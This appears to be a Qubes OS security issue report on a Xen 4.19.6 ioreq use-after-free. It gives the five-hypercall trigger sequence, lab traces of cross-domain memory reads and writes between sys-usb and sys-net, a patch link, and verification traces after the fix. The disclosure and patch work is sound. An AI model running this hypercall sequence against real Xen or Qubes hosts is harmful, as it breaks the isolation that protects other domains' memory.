### Qubes OS release

Qubes OS 4.3.2 (`xen-hypervisor-4.19.6-6.fc41.x86_64`).

### Brief summary

A PV device-model stubdomain (`sys-net-dm` or `sys-usb-dm`, holding `XSM_DM_PRIV` over its paired HVM) can leave a freed host domheap page mapped read/write in the HVM's EPT/NPT and IOMMU tables on `xen-4.19.6`.

Qubes runs QEMU for `sys-net` and `sys-usb` in these stubdomains so that a guest that takes over its QEMU still can't reach other domains. This bug lets code in the stubdomain get past that: in the run below (nested 4.3.2 lab), `sys-usb` read and wrote a marker in `sys-net`'s memory through the freed page. The lab gave the test root in `sys-usb-dm`; getting code running there first, for example through a QEMU bug, was not part of the test.

Five hypercalls from the stubdomain trigger it:
1. `XEN_DMOP_create_ioreq_server` (`ioservid=1`).
2. `XEN_DMOP_set_ioreq_server_state(enabled=1)`: calls `hvm_remove_ioreq_gfn()` while `iorp->gfn == INVALID_GFN`.
3. `XEN_DMOP_get_ioreq_server_info` (`ioreq_gfn=0xfeff0`): `ioreq_server_get_info()` (`xen/common/ioreq.c:744-789`) maps `0xfeff0` onto the enabled server (`count_info = PGC_allocated | 2`, `p2m_ram_rw`).
4. `XENMEM_decrease_reservation(0xfeff0)`: removes `0xfeff0` from P2M, clears `PGC_allocated`, drops `count_info` `2 -> 1`.
5. `XEN_DMOP_destroy_ioreq_server`: `hvm_add_ioreq_gfn()` (`xen/arch/x86/hvm/ioreq.c:184-200`) re-inserts `0xfeff0` as `p2m_ram_rw` despite `PGC_allocated == 0`, then `destroy_ring_for_helper()` drops the last ref (`1 -> 0` -> `free_domheap_page()`).

### Steps to reproduce

On an isolated test Qubes 4.3.2 host, issue the 5-hypercall sequence as `root` in `sys-usb-dm` against `sys-usb`, then inspect `0xfeff0` in `sys-usb` after another domain allocates domheap pages.

### Expected behavior

Enabling an unmapped `ioreq` server or mapping legacy GFNs onto an already-enabled server fails (`-EINVAL` / `-EBUSY`), and `hvm_add_ioreq_gfn()` checks `iorp->p2m_removed` and `PGC_allocated` before P2M insertion.

### Actual behavior

`0xfeff0` remains mapped `p2m_ram_rw` in the HVM's EPT after `free_domheap_page()`, creating a cross-domain read/write alias once reallocated.

### Additional information

Patch (`xen-4.19.6`): [`11325-xen-419-ioreq-p2m-uaf.patch`](https://github.com/faycalbaklouti/qubes-os-security-lab/blob/main/patches/verified/xen-qemu/11325-xen-419-ioreq-p2m-uaf.patch)

Observed on Qubes OS 4.3.2 in a nested KVM lab (`xen-hypervisor-4.19.6-6`). The sequence ran as root inside the real `sys-usb-dm` against `sys-usb`:

```text
create       rc=0 errno=0 (none)
enable       rc=0 errno=0 (none)
get_info     rc=0 errno=0 (none)
ioreq_gfn=0xfeff0 bufioreq_gfn=0x0
decrease     rc=1 nr_done=1 errno=0 (none)
destroy      rc=0 errno=0 (none)
```

Afterwards the stale GFN `0xfeff0` in `sys-usb` and a page newly mapped at `0x18000` are the same machine page. A value written through one is read back through the other:

```text
map target=3 gfn=0x18000 va=0x7a45620db000 rc=0 errno=0 (none)
write[0]=0x1111222233334444 readback=0x1111222233334444
map target=3 gfn=0xfeff0 va=0x7f2923bbd000 rc=0 errno=0 (none)
read[0]=0x1111222233334444 read[1]=0x0000000000000000
```

The before trace also shows `sys-usb` reading and writing a marker placed in `sys-net`'s memory through `0xfeff0000`. With the patch booted, `enable` fails with `EINVAL` and `0xfeff0` is no longer mapped (`PROBE_MAPPED=0`) from dom0, from `sys-usb-dm` and from `sys-net-dm`; `sys-net` and `sys-usb` keep working. On one alternate order (create, get_info, decrease, enable, destroy) the patched Xen crashes the test HVM (`domain_crash called from arch/x86/hvm/ioreq.c:195`); that is the patch's response when the page is no longer allocated.

Full traces (verbatim; only lab host names removed):

<details><summary>Before: live run on Qubes OS 4.3.2 (nested lab), stale P2M alias and cross-domain read/write</summary>

The later sections of this file go beyond this issue (a lab-assisted dom0 step) and are cut here.

```text
LIVE LAB: Qubes OS 4.3.2 on AWS nested KVM (xen-hypervisor-4.19.6-6.fc41.x86_64, kernel-6.18.64-1.qubes.fc41.x86_64)
TEST: XEN-419-M5-01 — Live host physical-page UAF, cross-domain read/write (sys-usb <-> sys-net), real sys-usb-dm trigger, and lab-assisted dom0 userspace code execution
WORKING LIFECYCLE ORDER: create_ioreq_server -> set_ioreq_server_state(enabled=1) -> get_ioreq_server_info -> XENMEM_decrease_reservation(ioreq_gfn) -> destroy_ioreq_server
CLAIM BOUNDARY: Demonstrates live host-page UAF, cross-domain R/W, real sys-usb-dm trigger, and lab-assisted dom0 code execution with controlled placement; NOT an unassisted standalone full-chain exploit (first-stage QEMU RCE, attacker-only allocator grooming, and live patched-Xen boot test remain separate).

=== 1. Live same-MFN two-way alias after reallocation (sys-usb 0x18000 <-> stale 0xfeff0) (alias-sys-usb-console.log) ===
map target=3 gfn=0x18000 va=0x7a45620db000 rc=0 errno=0 (none)
read[0]=0x0000000000000000 read[1]=0x0000000000000000
write[0]=0x1111222233334444 readback=0x1111222233334444
NEW_MAP_RC=0
map target=3 gfn=0xfeff0 va=0x7f2923bbd000 rc=0 errno=0 (none)
read[0]=0x1111222233334444 read[1]=0x0000000000000000
STALE_READ_RC=0
map target=3 gfn=0xfeff0 va=0x757cb42f9000 rc=0 errno=0 (none)
read[0]=0x1111222233334444 read[1]=0x0000000000000000
write[0]=0x5555666677778888 readback=0x5555666677778888
STALE_WRITE_RC=0
map target=3 gfn=0x18000 va=0x760db651e000 rc=0 errno=0 (none)
read[0]=0x5555666677778888 read[1]=0x0000000000000000
NEW_READBACK_RC=0
Name                                        ID   Mem VCPUs	State	Time(s)
Domain-0                                     0  4080    16     r-----     180.6
sys-net                                      1   384     2     -b----      79.8
sys-net-dm                                   2   144     1     -b----       4.3
sys-usb                                      3   284     2     -b----      74.3
sys-usb-dm                                   4   144     1     -b----       4.0
sys-firewall                                 5  3984     2     -b----     117.2
sys-whonix                                   6   500     2     -b----     674.9

=== 2. Live cross-domain HVM read (sys-usb reads sys-net marker 0x13572468deadbeef via stale 0xfeff0000) (cross-domain-hvm-read.log) ===
[ 1370.521698] M501_MEM: address=0xfeff0000 before0=0x13572468deadbeef before1=0x00000000000000

=== 3. Live cross-domain HVM write (sys-usb writes 0xfeedfacecafebeef, confirmed from dom0 on sys-net) (cross-domain-hvm-write.log) ===
[ 1370.521698] M501_MEM: address=0xfeff0000 before0=0x13572468deadbeef before1=0x00000000000000
[ 1392.977612] M501_MEM: address=0xfeff0000 before0=0x13572468deadbeef before1=0x00000000000000
[ 1392.978885] M501_MEM: address=0xfeff0000 wrote=0xfeedfacecafebeef readback=0xfeedfacecafebeef
map target=1 gfn=0x18000 va=0x7463ad3f4000 rc=0 errno=0 (none)
read[0]=0xfeedfacecafebeef read[1]=0x0000000000000000
Name                                        ID   Mem VCPUs	State	Time(s)
Domain-0                                     0  4080    16     r-----     210.7
sys-net                                      1   384     2     -b----      89.9
sys-net-dm                                   2   144     1     -b----       5.0
sys-usb                                      3   284     2     -b----     121.1
sys-usb-dm                                   4   144     1     -b----       4.7
sys-firewall                                 5  3984     2     -b----     133.7
sys-whonix                                   6   500     2     r-----     885.9

=== 4. Live M5-01 trigger executed as root inside real sys-usb-dm targeting sys-usb (domid 3) (stubdom-uaf-console.log) ===
[2026-12-02 13:12:06] # [2026-12-02 13:12:27] /tmp/m501_remote uaf 3; echo STUBDOM_UAF_RC=$?
[2026-12-02 13:12:27] create       rc=0 errno=0 (none)
[2026-12-02 13:12:27] ioservid=1
[2026-12-02 13:12:27] enable       rc=0 errno=0 (none)
[2026-12-02 13:12:27] get_info     rc=0 errno=0 (none)
[2026-12-02 13:12:27] ioreq_gfn=0xfeff0 bufioreq_gfn=0x0
[2026-12-02 13:12:27] decrease     rc=1 nr_done=1 errno=0 (none)
[2026-12-02 13:12:27] destroy      rc=0 errno=0 (none)
[2026-12-02 13:12:27] M5-01 alternate sequence completed target=3 stale_gfn=0xfeff0
[2026-12-02 13:12:27] NEXT: verify target is alive and prove reuse; this alone is not RCE.
[2026-12-02 13:12:27] STUBDOM_UAF_RC=0

=== 5. Live Xen dmesg during sys-usb-dm trigger (stubdom-uaf-xen.log) ===
[  293.493234] audit: type=1113 audit(1796217130.299:199): pid=5474 uid=0 auid=0 ses=2 msg='op=login id=0 exe="/usr/libexec/openssh/sshd-session" hostname=? addr=UNKNOWN terminal=ssh res=success'

[  310.628286] audit: type=1112 audit(1796217147.451:200): pid=5474 uid=0 auid=0 ses=2 msg='op=login id=0 exe="/usr/libexec/openssh/sshd-session" hostname=? addr=UNKNOWN terminal=ssh res=success'

[  310.645906] audit: type=1105 audit(1796217147.451:201): pid=5474 uid=0 auid=0 ses=2 msg='op=login id=0 exe="/usr/libexec/openssh/sshd-session" hostname=? addr=UNKNOWN terminal=ssh res=success'

[  310.666817] audit: type=2404 audit(1796217147.490:202): pid=5609 uid=0 auid=0 ses=2 msg='op=destroy kind=server fp=SHA256:d8:54:ab:d9:a8:01:66:a9:85:cd:f1:ab:e6:f9:ce:8a:b8:d6:93:d3:02:ab:81:21:45:0a:70:d0:9f:a2:e0:bd direction=? spid=5609 suid=0  exe="/usr/libexec/openssh/sshd-session" hostname=? addr=UNKNOWN terminal=? res=success'
```

(Excerpt: lines from `=== 6. Live lab-assisted dom0` on are omitted here; they are in the full file.)

Full file: https://github.com/faycalbaklouti/qubes-os-security-lab/blob/d99ad3fbd31c8735d513987f80ec8c77890721b6/traces/23-live-xen-m5-01-host-page-uaf-and-lab-assisted-dom0-rce.txt

</details>

<details><summary>After: same sequences against Xen 4.19.6 with the patch</summary>

```text
6936 534040 /root/live-verify/test_11325.gz.b32
=== [11325-1] Booted Patched Hypervisor & Domain State ===
Linux dom0 6.18.65-patched #1 SMP PREEMPT_DYNAMIC Thu Dec  3 12:03:24 UTC 2026 x86_64 GNU/Linux
xen_version            : 4.19.6
cc_compile_date        : Thu Dec  3 01:14:25 UTC 2026
build_id               : 394319b33f106e3a46a385bcfb81ec07f975faba
Name                                        ID   Mem VCPUs	State	Time(s)
Domain-0                                     0  4080     6     r-----     190.1
sys-usb                                      1   284     2     -b----     119.9
sys-usb-dm                                   2   144     1     -b----      81.3
sys-net                                      3   384     2     -b----     144.8
sys-net-dm                                   4   144     1     -b----       6.4
sys-firewall                                 5  3984     2     r-----     186.1
sys-whonix                                   6   500     2     r-----    1110.6
IDS: sys-net=3 sys-net-dm=4 sys-usb=1 sys-usb-dm=2
=== [11325-2] Live Trace-23 Sequence From dom0 Against Running HVM sys-net (domid=3) ===
create       rc=0 errno=0 (Success) ioservid=1
enable       rc=-1 errno=22 (Invalid argument)
get_info     rc=-1 errno=22 (Invalid argument) ioreq_gfn=0x0
destroy      rc=0 errno=0 (Success)
probe_gfn dom=3 gfn=0xfeff0 ioctl_rc=0 errno=0 (Success) frame_err=-22
PROBE_MAPPED=0
VERDICT_11325_PATH_A=NO_STALE_P2M_ALIAS_PASS
=== [11325-3] Live Trace-23 Sequence Executed as root INSIDE Real PV Stubdomain sys-usb-dm (domid=2) Against HVM sys-usb (domid=1) ===
[2026-12-03 12:53:34] uname -a; id; /tmp/test_11325 path_a 1; echo STUBDOM_PATH_A_RC=$?

[2026-12-03 12:53:34] Linux xen-stubdom 6.6.44-xen-stubdom #1 Mon Mar 24 14:22:43 UTC 2025 x86_64 x86_64 x86_64 GNU/Linux

[2026-12-03 12:53:34] uid=0 gid=0

[2026-12-03 12:53:34] create       rc=0 errno=0 (Success) ioservid=1

[2026-12-03 12:53:34] enable       rc=-1 errno=22 (Invalid argument)

[2026-12-03 12:53:34] get_info     rc=0 errno=0 (Success) ioreq_gfn=0xfeff0

[2026-12-03 12:53:34] decrease     rc=1 errno=0 (Success)

[2026-12-03 12:53:34] destroy      rc=0 errno=0 (Success)

[2026-12-03 12:53:34] probe_gfn dom=1 gfn=0xfeff0 ioctl_rc=0 errno=0 (Success) frame_err=-22

[2026-12-03 12:53:34] PROBE_MAPPED=0

[2026-12-03 12:53:34] VERDICT_11325_PATH_A=NO_STALE_P2M_ALIAS_PASS

[2026-12-03 12:53:34] STUBDOM_PATH_A_RC=0

[2026-12-03 12:53:34] # === [11325-4] Live Trace-23 Sequence Executed as root INSIDE Real PV Stubdomain sys-net-dm (domid=4) Against HVM sys-net (domid=3) ===
uname -a; id; /tmp/test_11325 path_a 3; echo STUBDOM_PATH_A_RC=$?

[2026-12-03 12:54:23] Linux xen-stubdom 6.6.44-xen-stubdom #1 Mon Mar 24 14:22:43 UTC 2025 x86_64 x86_64 x86_64 GNU/Linux

[2026-12-03 12:54:23] uid=0 gid=0

[2026-12-03 12:54:23] create       rc=0 errno=0 (Success) ioservid=1

[2026-12-03 12:54:23] enable       rc=-1 errno=22 (Invalid argument)

[2026-12-03 12:54:23] get_info     rc=-1 errno=22 (Invalid argument) ioreq_gfn=0x0

[2026-12-03 12:54:23] destroy      rc=0 errno=0 (Success)

[2026-12-03 12:54:23] probe_gfn dom=3 gfn=0xfeff0 ioctl_rc=0 errno=0 (Success) frame_err=-22

[2026-12-03 12:54:23] PROBE_MAPPED=0

[2026-12-03 12:54:23] VERDICT_11325_PATH_A=NO_STALE_P2M_ALIAS_PASS

[2026-12-03 12:54:23] STUBDOM_PATH_A_RC=0

[2026-12-03 12:54:23] # === [11325-5] Verify HVM sys-net & sys-usb Remain 100% Alive & Passing Real Network Traffic ===
Name                                        ID   Mem VCPUs	State	Time(s)
Domain-0                                     0  4080     6     r-----     199.8
sys-usb                                      1   284     2     -b----     124.3
sys-usb-dm                                   2   144     1     -b----     126.4
sys-net                                      3   384     2     -b----     149.9
sys-net-dm                                   4   144     1     -b----      50.7
sys-firewall                                 5  3984     2     -b----     194.2
sys-whonix                                   6   500     2     r-----    1187.3
_[2K
Device 'eth0' successfully activated with '4b4956f8-fe1a-3415-8588-d7e37342530f'.
Linux sys-net 6.18.64-1.qubes.fc41.x86_64 #1 SMP PREEMPT_DYNAMIC Tue Nov 24 07:25:54 UTC 2026 x86_64 GNU/Linux
lo               UNKNOWN        127.0.0.1/8 
eth0             UP             10.0.2.16/24 
vif5.0           UP             10.137.0.6/32 
PING 10.0.2.2 (10.0.2.2) 56(84) bytes of data.
64 bytes from 10.0.2.2: icmp_seq=1 ttl=255 time=1.88 ms
64 bytes from 10.0.2.2: icmp_seq=2 ttl=255 time=1.55 ms

--- 10.0.2.2 ping statistics ---
2 packets transmitted, 2 received, 0% packet loss, time 1003ms
rtt min/avg/max/mdev = 1.550/1.714/1.879/0.164 ms
Linux sys-usb 6.18.64-1.qubes.fc41.x86_64 #1 SMP PREEMPT_DYNAMIC Tue Nov 24 07:25:54 UTC 2026 x86_64 GNU/Linux
 12:54:29 up 26 min,  0 users,  load average: 0.00, 0.00, 0.00
=== [11325-6] Live Alternate Lifecycle Paths B2 & B1 (get_info BEFORE decrease_reservation) Against Disposable HVM Guest ===
--- Path B2 (create -> get_info -> decrease -> destroy) on cow-hvm-11325 (domid=7) ---
create       rc=0 errno=0 (Success) ioservid=1
get_info     rc=0 errno=0 (Success) ioreq_gfn=0xfeff0
decrease     rc=1 errno=0 (Success)
destroy      rc=0 errno=0 (Success)
probe_gfn dom=7 gfn=0xfeff0 ioctl_rc=0 errno=0 (Success) frame_err=-22
PROBE_MAPPED=0
VERDICT_11325_path_b2=NO_STALE_P2M_PASS
--- Path B1 (create -> get_info -> decrease -> enable -> destroy) on cow-hvm-11325 (domid=7) ---
create       rc=0 errno=0 (Success) ioservid=1
get_info     rc=-1 errno=22 (Invalid argument) ioreq_gfn=0x0

--- Path B1 (fresh HVM domid=9: create -> get_info -> decrease -> enable -> destroy) ---
create       rc=0 errno=0 (Success) ioservid=1
get_info     rc=0 errno=0 (Success) ioreq_gfn=0xfeff0
decrease     rc=1 errno=0 (Success)
enable       rc=0 errno=0 (Success)
destroy      rc=0 errno=0 (Success)
probe_gfn dom=9 gfn=0xfeff0 ioctl_rc=0 errno=0 (Success) frame_err=-22
PROBE_MAPPED=0
VERDICT_11325_path_b1=NO_STALE_P2M_PASS
--- Xen hypervisor dmesg tail after Path B1 ---
(d9) e820 map has 7 items:
(d9)   0: 0000000000000000 - 000000000009fc00 = 1 RAM
(d9)   1: 000000000009fc00 - 00000000000a0000 = 2 RESERVED
(d9)   2: 00000000000f0000 - 0000000000100000 = 2 RESERVED
(d9)   3: 0000000000100000 - 0000000017fff000 = 1 RAM
(d9)   4: 0000000017fff000 - 0000000018000000 = 2 RESERVED
(d9)   5: 00000000fc000000 - 00000000fc00b000 = 4 NVS
(d9)   6: 00000000fc00b000 - 0000000100000000 = 2 RESERVED
(d9) enter handle_19:
(d9)   NULL
(d9) Booting from ROM...
(d9) Booting from ca00:0054
(XEN) d9v0: upcall vector f3
(XEN) domain_crash called from arch/x86/hvm/ioreq.c:195
(XEN) Domain 9 reported crashed by domain 0 on cpu#0:
Name                                        ID   Mem VCPUs	State	Time(s)
Domain-0                                     0  4080     6     r-----     232.6
sys-usb                                      1   284     2     -b----     133.1
sys-usb-dm                                   2   144     1     -b----     126.7
sys-net                                      3   384     2     -b----     165.7
sys-net-dm                                   4   144     1     -b----      51.1
sys-firewall                                 5  3984     2     -b----     207.9
sys-whonix                                   6   500     2     -b----    1283.0
=== [11325-VERIFICATION-PASS] ===
```

Full file: https://github.com/faycalbaklouti/qubes-os-security-lab/blob/d99ad3fbd31c8735d513987f80ec8c77890721b6/traces/33-live-xen-11325-ioreq-p2m-uaf-post-fix.txt

</details>

Written with AI assistance.
